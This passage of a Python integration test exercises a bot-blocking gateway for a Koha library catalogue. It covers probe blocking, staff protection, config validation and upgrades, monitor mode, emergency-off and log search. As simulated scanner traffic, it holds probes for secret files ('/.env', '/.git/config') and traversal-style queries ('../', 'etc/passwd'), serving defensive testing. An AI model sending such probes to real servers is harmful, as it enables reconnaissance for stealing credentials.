    for q in ("Cats; dogs", "Simon & Schuster", "C++ | Rust", "etc/passwd: a history", "../"):
        check(f"a search for {q} still works", '"path"' in req("/cgi-bin/koha/opac-search.pl?q=" + urllib.parse.quote(q), ip=IP, cookie=cookie)[2])
    cfg["policy"]["not_found_block"] = {"enabled": True, "after": 3, "window_secs": 600, "block_secs": 3600}; use()
    for p in ("/.env", "/.git/config", "/wp-login.php"): req("/cgi-bin/koha" + p, ip="198.18.10.1")
    check("someone who keeps probing is blocked altogether", banned("198.18.10.1/32"))

    def staff(ip, **more): return json.loads(admin("POST", "/api/v1/staff", {"forwarded": ip, **more})[2])
    STAFF = "198.18.20.5"
    check("a staff address is remembered", staff(STAFF, library=["198.18.21.0/28"])["noted"] == STAFF)
    check("a relay never is", staff("127.0.0.1")["noted"] is None)
    for p in ("/.env", "/.git/config", "/wp-login.php", "/x.php/.env"): req("/cgi-bin/koha" + p, ip=STAFF)
    trap = re.search(r'/cgi-bin/koha/opac-archive-[^"]+', req("/cgi-bin/koha/opac-html.pl", ip="198.18.9.3")[2])
    if trap: req(trap.group(0), ip="198.18.21.3")
    check("nothing automatic blocks it", trap and not banned(STAFF + "/32") and not banned("198.18.21.3/32") and req(MAIN, ip=STAFF)[0] == 200)
    open(os.path.join(SHARED, "known-bad.txt"), "w").write("198.18.20.0/24\n198.18.22.0/24\n"); os.utime(os.path.join(SHARED, "known-bad.txt"), (time.time() + 5,) * 2)
    use(known_bad={"mode": "block"})
    check("not even the known-bad list", req(MAIN, ip=STAFF)[0] == 200 and req(MAIN, ip="198.18.22.1")[0] == 403)
    s, _, b = admin("POST", "/api/v1/bans", {"target": "198.18.20.0/24"})
    check("nor can it be blocked by hand", s == 400 and "staff" in b, b)
    good = json.dumps(cfg)
    def refused_cfg(name, change, words="staff"):
        """Every way in must refuse it and leave the running settings alone."""
        broken = json.loads(good); change(broken)
        r = json.loads(admin("POST", "/api/v1/config/validate", broken)[2])
        s, _, b = admin("PUT", "/api/v1/config", broken)
        open(cfg_path, "w").write(json.dumps(broken)); s2, _, b2 = admin("POST", "/api/v1/reload")
        cand = os.path.join(work, "cand.json"); json.dump(broken, open(cand, "w"))
        cli = subprocess.run([BIN, "check", "--config", cand, "--state", work], capture_output=True, text=True)
        open(cfg_path, "w").write(good)
        check(name, not r["ok"] and s == 400 and s2 == 400 and words in b and words in b2 and cli.returncode == 1 and words in cli.stderr and req(MAIN, ip=STAFF)[0] == 200, f"{r} {s} {b} {s2} {b2} {cli}")
    refused_cfg("settings that block a staff address are refused", lambda c: c["policy"]["deny_cidrs"].append("198.18.20.0/24"))
    refused_cfg("a rule that blocks a branch is refused", lambda c: c["rules"].insert(0, {"name": "oops", "action": "deny", "cidrs": ["198.18.21.0/24"]}))
    refused_cfg("a rule that refuses every page is refused", lambda c: c["rules"].insert(0, {"name": "oops", "action": "deny", "path_prefix": ["/cgi-bin/koha/opac-main.pl"]}), "")
    refused_cfg("a setting it does not know is refused", lambda c: c["policy"].update(nonsense=1), "nonsense")
    refused_cfg("alerts without an address are refused", lambda c: c.update(alerts={"enabled": True, "to": []}), "address")
    risky = json.loads(good); risky["policy"]["deny_cidrs"].append("198.18.20.0/24"); risky["server"]["mode"] = "monitor"
    r = json.loads(admin("POST", "/api/v1/config/validate", risky)[2])
    check("in Watch only the same is a warning", r["ok"] and any(c["code"] == "staff_would_block" for c in r["checks"]), str(r))
    risky["server"]["mode"] = "off"
    check("Off is always accepted", json.loads(admin("POST", "/api/v1/config/validate", risky)[2])["ok"])
    cfg = before; cfg["server"]["mode"] = mode; json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")

    NEW33 = "opac-serial-issues|opac-imageviewer|opac-course-reserves|opac-course-details|opac-browser|opac-tags_subject|opac-overdrive-search|"
    old = json.loads(json.dumps(cfg))
    old["rules"] = [r for r in old["rules"] if r["name"] not in ("browser-headers", "no-language", "oai-rate", "oai", "login-rate")]
    old["rate_limits"] = [l for l in old["rate_limits"] if l["name"] not in ("oai", "login")]
    for r in old["rules"]:
        if r["name"] in ("catalog-check", "catalog-rate"):
            r["path_regex"] = r["path_regex"].replace(NEW33, "").replace("opac-basket|opac-downloadcart|opac-downloadshelf|", "").replace("opac-showmarc|", "").replace("|^/cgi-bin/koha/unapi$", "")
    p = subprocess.run([BIN, "upgrade-config", "--config", "-"], input=json.dumps(old), capture_output=True, text=True)
    up = json.loads(p.stdout)
    names = [r["name"] for r in up["rules"]]
    check("saved settings from 0.1.15 are brought up to date", names == [r["name"] for r in cfg["rules"]] and up["rules"] == cfg["rules"] and "oai" in [l["name"] for l in up["rate_limits"]], p.stderr)
    for r in old["rules"]:
        if r["name"] in ("catalog-check", "catalog-rate"):
            r["path_regex"] = next(x["path_regex"] for x in cfg["rules"] if x["name"] == r["name"]).replace(NEW33, "").replace("opac-basket|opac-downloadcart|opac-downloadshelf|", "")
    p32 = subprocess.run([BIN, "upgrade-config", "--config", "-"], input=json.dumps(old), capture_output=True, text=True)
    check("so are those from 0.1.32", json.loads(p32.stdout)["rules"] == cfg["rules"] and "covers the cart page" in p32.stderr, p32.stderr)
    for r in old["rules"]:
        if r["name"] in ("catalog-check", "catalog-rate"):
            r["path_regex"] = next(x["path_regex"] for x in cfg["rules"] if x["name"] == r["name"]).replace(NEW33, "")
    p33 = subprocess.run([BIN, "upgrade-config", "--config", "-"], input=json.dumps(old), capture_output=True, text=True)
    check("and those from 0.1.33", json.loads(p33.stdout)["rules"] == cfg["rules"] and "serial issue" in p33.stderr, p33.stderr)
    for r in old["rules"]:
        if r["name"] == "catalog-check":
            r["path_regex"] = "^/cgi-bin/koha/opac-search\\.pl$"
    pc = subprocess.run([BIN, "upgrade-config", "--config", "-"], input=json.dumps(old), capture_output=True, text=True)
    check("a page list the library edited is left alone", next(r for r in json.loads(pc.stdout)["rules"] if r["name"] == "catalog-check")["path_regex"] == "^/cgi-bin/koha/opac-search\\.pl$", pc.stderr)
    p2 = subprocess.run([BIN, "upgrade-config", "--config", "-"], input=p.stdout, capture_output=True, text=True)
    check("and upgrading twice changes nothing", json.loads(p2.stdout) == up and "already up to date" in p2.stderr, p2.stderr)
    spread_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) SpreadCrawler/1.0"
    for i in range(12):
        req(f"/cgi-bin/koha/opac-search.pl?q=x{i}&count=50", ip=f"198.51.{i}.7", ua=spread_ua)
    s, _, b = admin("GET", "/api/v1/stats"); groups = json.loads(b).get("crawler_groups", [])
    g = next((g for g in groups if g["user_agent"] == spread_ua), None)
    check("a crawler spread over many networks is shown as one group", g is not None and g["addresses"] == 12 and g["networks"] == 12 and g["solved"] == 0, json.dumps(groups)[:300])
    reached = {(r["why"], r["page"]): r["count"] for r in json.loads(b).get("reached", [])}
    check("what reached Koha is broken down by reason and page", reached.get(("pass", "search"), 0) >= 1 and reached.get(("default", "home"), 0) >= 1 and not any(w == "catalog-check" for w, _ in reached), str(reached)[:300])
    admin("POST", "/api/v1/attack", {"on": True, "secs": 60})
    s, h, b = req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.150")
    check("under-attack mode challenges everything at higher difficulty", 'data-bits="14"' in b, f"{s}")
    admin("POST", "/api/v1/attack", {"on": False})
    cfg["server"]["mode"] = "monitor"
    s, _, b = admin("PUT", "/api/v1/config", cfg)
    check("config pushed live", s == 200 and json.loads(b)["ok"], b)
    s, h, b = req(SEARCH, ip="198.51.100.99", ua="GPTBot")
    check("monitor mode lets traffic through", s == 200 and json.loads(b)["path"].startswith("/opac/"))
    ev = json.loads(admin("GET", "/api/v1/events?since=0&limit=5")[2])["events"][-1]
    check("monitor mode still records what it would have done", ev["action"] == "deny" and ev["monitor"] is True, json.dumps(ev))
    for i in range(5):
        req(f"/cgi-bin/koha/nothere-{i}.pl", ip="203.0.113.68")
    check("Watch only places no block for missing pages", not banned("203.0.113.68/32"))
    cfg["policy"]["country_auto_block"] = {"enabled": True, "requests": 50}
    admin("PUT", "/api/v1/config", cfg)
    for i in range(130):
        req("/cgi-bin/koha/opac-main.pl", ip="173.245.48.10", headers=via("VN", i))
    check("nor for a busy country", not any(a["cc"] == "VN" for a in json.loads(admin("GET", "/api/v1/status")[2])["country_auto"]))
    cfg["policy"]["country_auto_block"] = {"enabled": False, "requests": 300}
    admin("PUT", "/api/v1/config", cfg)
    bad = dict(cfg, rules=[{"name": "broken", "action": "deny", "path_regex": "("}])
    s, _, b = admin("PUT", "/api/v1/config", bad)
    check("a broken config is rejected and the old one keeps running", s == 400 and json.loads(admin("GET", "/api/v1/status")[2])["mode"] == "monitor", b)
    lockout = dict(cfg, rules=[{"name": "everyone", "action": "deny", "path_regex": ".*"}] + cfg["rules"])
    s, _, b = admin("PUT", "/api/v1/config", lockout)
    check("settings that would lock readers out are refused, with the reason", s == 400 and "lock out ordinary readers" in b, b)
    cfg["server"]["mode"] = "enforce"; admin("PUT", "/api/v1/config", cfg)
    admin("POST", "/api/v1/bans", {"target": "203.0.113.201"})
    check("(before the switch) banned reader is refused", req("/cgi-bin/koha/opac-main.pl", ip="203.0.113.201")[0] == 403)
    out = subprocess.run([BIN, "emergency-off", "--config", cfg_path], capture_output=True, text=True)
    check("emergency-off reports success", out.returncode == 0 and "OFF" in out.stdout, out.stdout + out.stderr)
    check("after emergency-off the mode is off", json.loads(admin("GET", "/api/v1/status")[2])["mode"] == "off")
    s, h, b = req(SEARCH, ip="203.0.113.201", ua="GPTBot")
    check("and everything passes straight through, bans cleared", s == 200 and json.loads(b)["path"].startswith("/opac/"), f"{s}")
    check("the settings file says off too (survives restart)", json.load(open(cfg_path))["server"]["mode"] == "off")
    json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    s, _, b = admin("GET", "/metrics")
    check("Prometheus metrics", 'koha_sentinel_requests_total{instance="demo",decision="deny"}' in b)
    s, _, b = admin("GET", "/api/v1/logs?ip=198.51.100.0/24&limit=5")
    lg = json.loads(b)
    check("log search filters stored history by network", s == 200 and lg["result"]["total"] > 0 and all(e["ip"].startswith("198.51.100.") for e in lg["result"]["events"]) and len(lg["result"]["events"]) <= 5, b[:200])
    s, _, b = admin("GET", "/api/v1/logs?action=deny&text=gptbot")
    lg = json.loads(b)["result"]
    check("log search by outcome and text", lg["total"] >= 1 and all(e["action"] == "deny" and "gptbot" in e["user_agent"].lower() for e in lg["events"]), str(lg)[:200])
    check("history is written to a file per day", any(n.startswith("events-") for n in os.listdir(os.path.join(work, "history"))))
    s, _, b = admin("GET", "/api/v1/logs?ip=not-an-address")
    check("a bad address filter is refused in words", s == 400 and "not an IP" in b)
    cfg["events"]["history_days"] = 60
    json.dump(cfg, open(cfg_path, "w")); s, _, b = admin("POST", "/api/v1/reload")
    check("keeping more than 30 days of logs is refused", s != 200 and "30 days" in b, f"{s} {b[:120]}")
    cfg["events"]["history_days"] = 5; json.dump(cfg, open(cfg_path, "w")); admin("POST", "/api/v1/reload")
    admin("POST", "/api/v1/attack", {"on": True, "secs": 0})
    admin("POST", "/api/v1/restart")
    check("restart request exits with the restart code", procs[1].wait(timeout=10) == 75)
    procs[1] = subprocess.Popen([BIN, "run", "--config", cfg_path], stderr=open(os.path.join(work, "gate2.log"), "w"))
    st = {}
    for _ in range(100):
        try:
            st = json.loads(admin("GET", "/api/v1/status")[2]); break
        except Exception: time.sleep(0.05)
    check("a manual under-attack switch survives a restart", st.get("under_attack_forced") is True, json.dumps(st)[:200])
    # Blocks that 0.1.28 placed while in Watch only go when 0.1.29 starts.
    procs[1].terminate(); procs[1].wait(timeout=10)
    now = int(time.time())
    old_ban = lambda net, reason: {"net": net, "expires": now + 9000, "reason": reason, "created": now}
    json.dump([old_ban("203.0.113.70/32", "3 missing pages in 10 min"), old_ban("203.0.113.71/32", "by hand")], open(os.path.join(work, "bans.json"), "w"))
    cfg["server"]["mode"] = "monitor"; json.dump(cfg, open(cfg_path, "w"))
    procs[1] = subprocess.Popen([BIN, "run", "--config", cfg_path], stderr=open(os.path.join(work, "gate3.log"), "w"))
    for _ in range(100):
        try: admin("GET", "/api/v1/status"); break
        except Exception: time.sleep(0.05)
    check("blocks left over from Watch only are dropped at start, others kept", not banned("203.0.113.70/32") and banned("203.0.113.71/32"))

    print("Starting with settings that can't be used")
    def start(text, name):
        """Restarts on this settings file; returns the status, or None."""
        procs[1].terminate(); procs[1].wait(timeout=10)
        open(cfg_path, "w").write(text)
        procs[1] = subprocess.Popen([BIN, "run", "--config", cfg_path], stderr=open(os.path.join(work, name), "w"))
        for _ in range(100):
            try: return json.loads(admin("GET", "/api/v1/status")[2])
            except Exception: time.sleep(0.05)
    cfg["server"]["mode"] = "enforce"; good = json.dumps(cfg)
    st = start(good, "gate4.log")
    check("good settings start without a complaint", st and st["mode"] == "enforce" and not st["problem"], str(st)[:200])
    broken = json.loads(good); broken["policy"]["difficulty_typo"] = 1
    for name, text in (("a setting it does not know", json.dumps(broken)), ("a file cut in half", good[: len(good) // 2]), ("an empty file", "")):
        st = start(text, "gate5.log")
        check(f"{name}: the last good settings are used and the problem is shown", st and st["mode"] == "enforce" and "can't be used" in (st["problem"] or "") and req("/cgi-bin/koha/opac-main.pl", ip="198.18.30.1")[0] == 200, str(st)[:300])
    locked = json.loads(good); locked["policy"]["deny_cidrs"].append("198.18.20.0/24")
    st = start(json.dumps(locked), "gate6.log")
    check("settings edited by hand that would shut staff out are not used", st and "staff" in (st["problem"] or "") and req("/cgi-bin/koha/opac-main.pl", ip="198.18.20.5")[0] == 200, str(st)[:300])
    start(good, "gate7.log"); open(cfg_path, "w").write(json.dumps(broken))
    out = subprocess.run([BIN, "emergency-off", "--config", cfg_path], capture_output=True, text=True)
    check("the emergency switch works on a broken file too", out.returncode == 0 and json.loads(admin("GET", "/api/v1/status")[2])["mode"] == "off", out.stdout + out.stderr)
    st = start(open(cfg_path).read(), "gate8.log")
    check("and it stays off after a restart", st and st["mode"] == "off", str(st)[:200])
    procs[1].terminate(); procs[1].wait(timeout=10); os.unlink(os.path.join(work, "config.last-good.json"))
    broken["server"]["mode"] = "enforce"
    st = start(json.dumps(broken), "gate9.log")
    check("with no good settings to fall back on, everyone is let through", st and st["mode"] == "off" and st["problem"] and req("/cgi-bin/koha/opac-search.pl?q=a", ip="198.18.30.2", ua="GPTBot")[0] == 200, str(st)[:300])
    s, _, b = admin("PUT", "/api/v1/config", cfg)
    check("saving good settings again clears the problem", s == 200 and json.loads(admin("GET", "/api/v1/status")[2])["problem"] is None, b)
finally:
    for p in procs:
        if p.poll() is None: p.terminate()
print(f"\n{passed} passed, {failed} failed   (logs: {work}/gate.log)")
sys.exit(1 if failed else 0)
